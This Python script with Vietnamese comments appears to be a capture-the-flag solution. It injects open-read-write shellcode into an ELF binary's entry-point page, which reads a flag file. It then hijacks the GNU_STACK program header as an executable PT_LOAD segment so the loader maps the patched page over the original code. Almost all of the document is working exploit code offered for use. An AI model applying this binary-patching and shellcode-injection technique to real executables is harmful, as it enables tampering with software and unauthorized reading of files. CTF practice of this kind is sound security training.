import struct

# Các thông số của file selfsigned-amd64
ENTRY_POINT = 0x487520
PHDR_OFFSET = 64
PHDR_SIZE = 56
GNU_STACK_INDEX = 5

PAGE_START_VADDR = ENTRY_POINT & ~0xfff  # 0x487000
OFFSET_IN_PAGE = ENTRY_POINT & 0xfff      # 0x520

# Original file offset của segment chứa Entry Point
ORIG_FILE_OFFSET = PAGE_START_VADDR - 0x400000

orig_file = "selfsigned-amd64"
out_file = "exploit"

# ORW Shellcode (Open, Read, Write, Exit)
# Trực tiếp đọc /home/ctf/flag.txt và in ra Stdout
shellcode = (
    b"\xeb\x39"                           # jmp 59 (nhảy đến phần khai báo chuỗi)
    b"\x5f"                               # pop rdi (lấy địa chỉ chuỗi /home/ctf/flag.txt)
    
    # sys_open
    b"\x48\x31\xf6"                       # xor rsi, rsi (flags = O_RDONLY)
    b"\x48\x31\xd2"                       # xor rdx, rdx (mode = 0)
    b"\xb8\x02\x00\x00\x00"               # mov eax, 2
    b"\x0f\x05"                           # syscall
    
    # sys_read
    b"\x48\x89\xc7"                       # mov rdi, rax (fd = file vừa mở)
    b"\x48\x89\xe6"                       # mov rsi, rsp (đọc thẳng vào vùng nhớ Stack)
    b"\xba\x00\x04\x00\x00"               # mov edx, 1024 (đọc tối đa 1024 bytes)
    b"\x31\xc0"                           # xor eax, eax (sys_read = 0)
    b"\x0f\x05"                           # syscall
    
    # sys_write
    b"\x48\x89\xc2"                       # mov rdx, rax (count = số byte thực tế đã đọc)
    b"\xbf\x01\x00\x00\x00"               # mov edi, 1 (stdout)
    b"\x48\x89\xe6"                       # mov rsi, rsp (vùng nhớ đang chứa cờ)
    b"\xb8\x01\x00\x00\x00"               # mov eax, 1 (sys_write = 1)
    b"\x0f\x05"                           # syscall
    
    # sys_exit
    b"\x48\x31\xff"                       # xor rdi, rdi (status = 0)
    b"\xb8\x3c\x00\x00\x00"               # mov eax, 60 (sys_exit = 60)
    b"\x0f\x05"                           # syscall
    
    # Call trick để lấy con trỏ chuỗi một cách an toàn
    b"\xe8\xc2\xff\xff\xff"               # call -62 (nhảy ngược lại lệnh pop rdi)
    b"/home/ctf/flag.txt\x00"             # Tên file cần đọc
)

with open(orig_file, "rb") as f:
    data = bytearray(f.read())

# 1. Trích xuất chính xác 4KB dữ liệu gốc (Kỹ thuật Shadow Copy)
original_page = data[ORIG_FILE_OFFSET : ORIG_FILE_OFFSET + 0x1000]

# 2. Ghi đè Shellcode ORW vào đúng vị trí Entry Point
new_page = bytearray(original_page)
new_page[OFFSET_IN_PAGE : OFFSET_IN_PAGE + len(shellcode)] = shellcode

# 3. Gắn trang nhớ mới này vào cuối file (đảm bảo chia hết cho 4KB)
new_p_offset = (len(data) + 0xfff) & ~0xfff
data += b"\x00" * (new_p_offset - len(data))
data += new_page

# 4. Biến GNU_STACK thành PT_LOAD để đánh lừa Loader
off = PHDR_OFFSET + GNU_STACK_INDEX * PHDR_SIZE
data[off:off+4]   = struct.pack("<I", 1)                  # PT_LOAD
data[off+4:off+8] = struct.pack("<I", 5)                  # PF_R | PF_E (Read + Exec)
data[off+8:off+16] = struct.pack("<Q", new_p_offset)      # File Offset
data[off+16:off+24] = struct.pack("<Q", PAGE_START_VADDR) # Virtual Addr đè lên Entry Point cũ
data[off+24:off+32] = struct.pack("<Q", PAGE_START_VADDR) # Physical Addr
data[off+32:off+40] = struct.pack("<Q", 0x1000)           # Size trên file
data[off+40:off+48] = struct.pack("<Q", 0x1000)           # Size trên RAM
data[off+48:off+56] = struct.pack("<Q", 0x1000)           # Alignment

with open(out_file, "wb") as f:
    f.write(data)

print(f"[*] Đã tạo thành công {out_file}")